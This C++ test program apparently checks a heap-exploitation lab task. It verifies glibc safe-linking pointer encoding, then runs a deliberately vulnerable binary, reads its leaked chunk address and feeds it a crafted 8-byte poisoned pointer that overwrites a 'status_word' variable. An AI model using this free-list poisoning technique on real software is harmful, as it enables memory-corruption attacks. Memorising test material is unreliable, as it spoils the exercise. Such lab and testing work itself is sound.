#include "elfutil.hpp"

#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

#include <cerrno>
#include <csignal>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>

namespace {

int failures = 0;

void expect_true(bool value, const char *name) {
    if (value) {
        std::printf("[PASS] %s\n", name);
    } else {
        std::printf("[FAIL] %s\n", name);
        ++failures;
    }
}

bool write_all(int fd, const void *data, std::size_t size) {
    const unsigned char *p = static_cast<const unsigned char *>(data);
    std::size_t left = size;
    while (left > 0) {
        ssize_t w = ::write(fd, p, left);
        if (w < 0) {
            if (errno == EINTR) {
                continue;
            }
            return false;
        }
        p += static_cast<std::size_t>(w);
        left -= static_cast<std::size_t>(w);
    }
    return true;
}

bool read_line(int fd, std::string &line) {
    line.clear();
    char c = 0;
    for (;;) {
        ssize_t r = ::read(fd, &c, 1);
        if (r < 0) {
            if (errno == EINTR) {
                continue;
            }
            return false;
        }
        if (r == 0) {
            return !line.empty();
        }
        line.push_back(c);
        if (c == '\n') {
            return true;
        }
        if (line.size() > 4096) {
            return false;
        }
    }
}

bool read_all(int fd, std::string &out) {
    char buf[4096];
    for (;;) {
        ssize_t r = ::read(fd, buf, sizeof(buf));
        if (r < 0) {
            if (errno == EINTR) {
                continue;
            }
            return false;
        }
        if (r == 0) {
            break;
        }
        out.append(buf, static_cast<std::size_t>(r));
    }
    return true;
}

std::uint64_t encode_ptr(std::uint64_t chunk, std::uint64_t target) {
    return (chunk >> 12) ^ target;
}

bool parse_chunk_address(const std::string &line, std::uint64_t &chunk) {
    std::size_t pos = line.find("chunk: ");
    if (pos == std::string::npos) {
        return false;
    }
    pos += 7;
    std::size_t end = pos;
    while (end < line.size()) {
        char c = line[end];
        bool hex = (c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F') || c == 'x' || c == 'X';
        if (!hex) {
            break;
        }
        ++end;
    }
    if (end <= pos) {
        return false;
    }
    std::string token = line.substr(pos, end - pos);
    errno = 0;
    char *stop = 0;
    unsigned long long val = std::strtoull(token.c_str(), &stop, 16);
    if (errno != 0 || stop == token.c_str() || *stop != '\0') {
        return false;
    }
    chunk = static_cast<std::uint64_t>(val);
    return true;
}

}

int main(void) {
    std::uint64_t symbol_addr = 0;
    bool resolved = resolve_symbol_address("build/vuln", "status_word", symbol_addr);
    expect_true(resolved, "resolve status_word symbol");
    expect_true(symbol_addr != 0, "status_word address nonzero");

    std::uint64_t sample_chunk = 0x5555555592a0ULL;
    std::uint64_t sample_target = 0x404070ULL;
    std::uint64_t encoded = encode_ptr(sample_chunk, sample_target);
    expect_true(encoded == ((sample_chunk >> 12) ^ sample_target), "safe-linking encoding math");

    std::vector<unsigned char> payload(8, 0);
    for (int i = 0; i < 8; ++i) {
        payload[static_cast<std::size_t>(i)] = static_cast<unsigned char>((encoded >> (i * 8)) & 0xffULL);
    }
    bool exact = payload.size() == 8 &&
        payload[0] == 0x29 && payload[1] == 0x15 && payload[2] == 0x15 &&
        payload[3] == 0x55 && payload[4] == 0x05 && payload[5] == 0x00 &&
        payload[6] == 0x00 && payload[7] == 0x00;
    expect_true(exact, "exact 8-byte payload");

    int in_pipe[2];
    int out_pipe[2];
    bool runtime_ok = false;
    if (pipe(in_pipe) == 0 && pipe(out_pipe) == 0) {
        pid_t pid = fork();
        if (pid == 0) {
            dup2(in_pipe[0], STDIN_FILENO);
            dup2(out_pipe[1], STDOUT_FILENO);
            dup2(out_pipe[1], STDERR_FILENO);
            close(in_pipe[0]);
            close(in_pipe[1]);
            close(out_pipe[0]);
            close(out_pipe[1]);
            char *const argv[] = {const_cast<char *>("build/vuln"), 0};
            execv("build/vuln", argv);
            _exit(127);
        } else if (pid > 0) {
            close(in_pipe[0]);
            close(out_pipe[1]);
            std::string first_line;
            std::uint64_t chunk_addr = 0;
            bool ok = read_line(out_pipe[0], first_line);
            ok = ok && parse_chunk_address(first_line, chunk_addr);
            if (ok) {
                std::uint64_t live_encoded = encode_ptr(chunk_addr, symbol_addr);
                std::vector<unsigned char> live_payload(8, 0);
                for (int i = 0; i < 8; ++i) {
                    live_payload[static_cast<std::size_t>(i)] = static_cast<unsigned char>((live_encoded >> (i * 8)) & 0xffULL);
                }
                std::string len_line = "8\n";
                ok = write_all(in_pipe[1], len_line.data(), len_line.size());
                ok = ok && write_all(in_pipe[1], live_payload.data(), live_payload.size());
            }
            close(in_pipe[1]);
            std::string rest;
            read_all(out_pipe[0], rest);
            close(out_pipe[0]);
            int status = 0;
            waitpid(pid, &status, 0);
            std::string output = first_line + rest;
            runtime_ok = ok && WIFEXITED(status) && WEXITSTATUS(status) == 42 && output.find("status updated") != std::string::npos;
        } else {
            close(in_pipe[0]);
            close(in_pipe[1]);
            close(out_pipe[0]);
            close(out_pipe[1]);
        }
    }
    expect_true(runtime_ok, "full runtime success");

    if (failures != 0) {
        std::printf("%d test(s) failed\n", failures);
        return 1;
    }
    std::printf("all tests passed\n");
    return 0;
}
